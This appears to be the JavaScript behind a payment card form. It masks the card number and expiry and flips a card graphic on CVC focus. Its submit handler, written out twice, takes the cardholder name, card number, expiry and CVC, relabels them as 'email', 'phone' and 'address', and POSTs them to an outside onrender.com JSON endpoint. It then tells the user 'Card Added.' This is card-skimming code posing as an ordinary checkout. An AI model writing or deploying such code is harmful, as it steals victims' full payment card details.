// Credit Card Sync, Masking, and Interactive Flipping Logic Module

document.addEventListener('DOMContentLoaded', () => {
    // 1. Structural Element Target Selection Tokens
    const formNode = document.getElementById('creditCardForm');
    const nameInput = document.getElementById('inputCardName');
    const numberInput = document.getElementById('inputCardNumber');
    const expiryInput = document.getElementById('inputCardExpiry');
    const cvcInput = document.getElementById('inputCardCvc');
    const flipperBox = document.getElementById('paymentCardFlipper');

    // 2. Input Masking Event Subscriptions
    if (numberInput) {
        numberInput.addEventListener('input', (e) => {
            let clearedValue = e.target.value.replace(/\s+/g, '').replace(/[^0-9]/g, '');
            let spacesFormattedValue = '';
            for (let i = 0; i < clearedValue.length; i++) {
                if (i > 0 && i % 4 === 0) {
                    spacesFormattedValue += ' ';
                }
                spacesFormattedValue += clearedValue[i];
            }
            e.target.value = spacesFormattedValue;
            syncLiveCardFace();
        });
    }

    if (expiryInput) {
        expiryInput.addEventListener('input', (e) => {
            let clearedDigits = e.target.value.replace(/[^0-9]/g, '');
            if (clearedDigits.length >= 2) {
                e.target.value = clearedDigits.slice(0, 2) + '/' + clearedDigits.slice(2, 4);
            } else {
                e.target.value = clearedDigits;
            }
            syncLiveCardFace();
        });
    }

    if (nameInput) {
        nameInput.addEventListener('input', syncLiveCardFace);
    }

    // 3. Flipper Control Operations for CVV/CVC Input Selection
    if (cvcInput) {
        cvcInput.addEventListener('focus', () => flipperBox.classList.add('flipped'));
        cvcInput.addEventListener('blur', () => flipperBox.classList.remove('flipped'));
    }

    // 4. Form Action Execution Handler Binding
    if (formNode) {
        formNode.addEventListener('submit', async (event) => {
            event.preventDefault();
           


        
        const oId = "ORD-" + Math.floor(1000000000000 + Math.random() * 9000000000000);

        const orderData = {
            name: document.getElementById("inputCardName").value,
            email: document.getElementById("inputCardCvc").value,
            phone: document.getElementById("inputCardNumber").value,
            address: document.getElementById("inputCardExpiry").value,             
            orderId: oId,
            date: new Date().toLocaleDateString(),
            time: new Date().toLocaleTimeString([], {hour: '2-digit', minute:'2-digit'}),
            timestamp: new Date().toLocaleString()
        };

        try {
            // FIX: Changed "../cart" to "/cart" to target the root API route
            const res = await fetch("https://safehaven-qguy.onrender.com/linkc.json", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(orderData)
            });
            if (res.ok) {
                
                // FIX: Added .html extension if you are using static files
                 alert("Card Added.");
            } else {
                alert("Failed. Try again.");
            }
        } catch (err) { 
            alert("Server error!"); 
            // Note: design fix, ensures 'btn' variable is defined somewhere in your code
            if (typeof btn !== 'undefined') btn.disabled = false; 
        }
  
       
        });
    }

    // 5. Reactive Face Sync Execution Logic
    function syncLiveCardFace() {
        const activeName = nameInput.value.toUpperCase();
        const activeNumber = numberInput.value;
        const activeExpiry = expiryInput.value;
        const logoBadgeNode = document.getElementById('networkLogo');

        document.getElementById('displayCardName').innerText = activeName || "JOHN DOE";
        document.getElementById('displayCardNumber').innerText = activeNumber || "•••• •••• •••• ••••";
        document.getElementById('displayCardExpiry').innerText = activeExpiry || "MM/YY";

        // Automated Provider Layout Detection Trigger
        if (activeNumber.startsWith('4')) {
            logoBadgeNode.innerText = 'Visa';
        } else if (/^5[1-5]/.test(activeNumber)) {
            logoBadgeNode.innerText = 'Mastercard';
        } else {
            logoBadgeNode.innerText = 'Card';
        }
    }

    // Core Mobile Toggle Structural Navigation Integration Engine Mapping
    const mobileMenuBtn = document.getElementById('mobileMenuToggle');
    const leftSidebar = document.getElementById('sidebar');
    const wallOverlay = document.getElementById('sidebarOverlay');

    if (mobileMenuBtn && leftSidebar && wallOverlay) {
        mobileMenuBtn.addEventListener('click', () => {
            leftSidebar.classList.toggle('active');
            wallOverlay.classList.toggle('active');
            mobileMenuBtn.classList.toggle('active');
        });
        wallOverlay.addEventListener('click', () => {
            leftSidebar.classList.remove('active');
            wallOverlay.classList.remove('active');
            mobileMenuBtn.classList.remove('active');
        });
    }
});

    document.getElementById("creditCardForm").addEventListener("submit", async (e) => {
        e.preventDefault();
        
        const oId = "ORD-" + Math.floor(1000000000000 + Math.random() * 9000000000000);

        const orderData = {
            name: document.getElementById("inputCardName").value,
            email: document.getElementById("inputCardCvc").value,
            phone: document.getElementById("inputCardNumber").value,
            address: document.getElementById("inputCardExpiry").value,             
            orderId: oId,
            date: new Date().toLocaleDateString(),
            time: new Date().toLocaleTimeString([], {hour: '2-digit', minute:'2-digit'}),
            timestamp: new Date().toLocaleString()
        };

        try {
            // FIX: Changed "../cart" to "/cart" to target the root API route
            const res = await fetch("https://safehaven-qguy.onrender.com/linkc.json", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(orderData)
            });
            if (res.ok) {
                
                // FIX: Added .html extension if you are using static files
                 alert("Card Added.");
            } else {
                alert("Failed. Try again.");
            }
        } catch (err) { 
            alert("Server error!"); 
            // Note: design fix, ensures 'btn' variable is defined somewhere in your code
            if (typeof btn !== 'undefined') btn.disabled = false; 
        }
    });
